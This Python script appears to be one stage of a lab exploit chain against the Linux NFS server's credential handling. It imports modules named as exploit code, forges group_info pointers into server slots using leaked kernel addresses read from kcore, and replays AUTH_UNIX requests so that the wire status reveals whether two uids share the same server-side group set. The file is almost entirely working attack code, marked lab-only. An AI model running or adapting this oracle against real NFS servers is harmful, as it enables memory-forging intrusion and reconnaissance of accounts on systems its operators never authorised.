#!/usr/bin/env python3
"""remote_oracle.py -- a WIRE-ONLY (no kcore decision) content oracle on the
blocked target's auth.unix.gid replacement group_info.

On a blocked target svcauth_unix_set_client() replaces the request's
cr_group_info with get_group_info(cache[uid]); same_creds() then compares that
object with the cred forged into slot t.  Forging G = cache[uid_target].gi and
replaying with AUTH_UNIX(uid_request,...) therefore answers

    11002 (match)  <=>  groups(cache[uid_target]) == groups(cache[uid_request])

i.e. it compares the two server-side group sets without any kcore.  With
uid_request an UNKNOWN uid (cache -> ngroups 0) this is exactly a remote
"does uid_target have zero groups" oracle.

kcore is used here ONLY to locate the leaked gi addresses / pick target
slots; the oracle result itself is the wire status.

LAB ONLY.  Non-destructive apart from arm stores on mark-proven pairs.
"""
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "ro%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/tf_remote_oracle_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)
import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402
import cl_util as U                                           # noqa: E402


def main():
    if not T.KCX.on:
        return 3
    ch = T._new_chain()
    sid = T.build_victim(ch, None, index=3)
    offmap, _blob, info = T.wire_map(ch, sid)
    if offmap is None:
        print("[!] no wire map: %s" % (info,), flush=True)
        return 3
    ch.map_offsets(sid, offmap)
    sl = None
    for _ in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            break
        time.sleep(2)
    if not sl:
        print("[!] no session in kcore", flush=True)
        return 3
    cand = sorted(i for i in offmap if i != info.get("anchor"))[3:6]
    held = {}
    for idx, uid in zip(cand, (0, 11, 4)):
        st = U.hold_uid(ch, T, Z, sid, idx, uid)
        if st != Z.E_OK:
            print("[!] hold uid %d on slot %d -> %s"
                  % (uid, idx, Z.status_name(st)), flush=True)
            return 3
        r = U.read_slot(T, Z, sl, idx)
        held[uid] = (idx, r)
    print("[*] held uids: %s" % {u: (i, hex(r["gi"])) for u, (i, r) in held.items()},
          flush=True)
    A = held[0][1]["gi"]           # root: server says 1 group [0]
    B = held[11][1]["gi"]          # unknown: 0 groups
    C = held[4][1]["gi"]           # sync: 1 group [65534]
    used = {i for i, _r in held.values()}
    pairs = [(w, t) for (w, t) in ch.pairs.get(sid, []) if t not in used and w not in used]
    print("[*] A=cache(0).gi=%#x B=cache(11).gi=%#x C=cache(4).gi=%#x pairs=%d"
          % (A, B, C, len(pairs)), flush=True)
    tests = [
        # name, forged G, request uid, expected match, why
        ("cache0_vs_unknown11", A, 11, False, "root has 1 group, 11 has 0"),
        ("cache11_vs_unknown12", B, 12, True, "both unknown -> both empty"),
        ("cache4_vs_known100", C, 100, True, "sync/_apt both {65534}"),
        ("cache0_vs_known100", A, 100, False, "{0} != {65534}"),
        ("cache4_vs_known101", C, 101, False, "{65534} != {102}"),
    ]
    ok = 0
    for n, (name, G, uid, want, why) in enumerate(tests):
        w, t = pairs[n]
        try:
            m, st = T.oracle(ch, sid, w, t, G, uid, 0, [], label=name)
        except Exception as exc:                               # noqa: BLE001
            print("[!] %s failed: %r" % (name, exc), flush=True)
            continue
        good = (m == want)
        ok += good
        print("[%s] %s: forge cache==%#x, request uid=%d empty gids -> "
              "%s (want %s: %s)"
              % ("OK" if good else "BAD", name, G, uid,
                 "11002 match" if m else ("10076 mismatch" if m is False else st),
                 "match" if want else "mismatch", why), flush=True)
    print("[S] %d/%d oracle predictions confirmed" % (ok, len(tests)), flush=True)
    return 0 if ok == len(tests) else 2


if __name__ == "__main__":
    sys.exit(main())
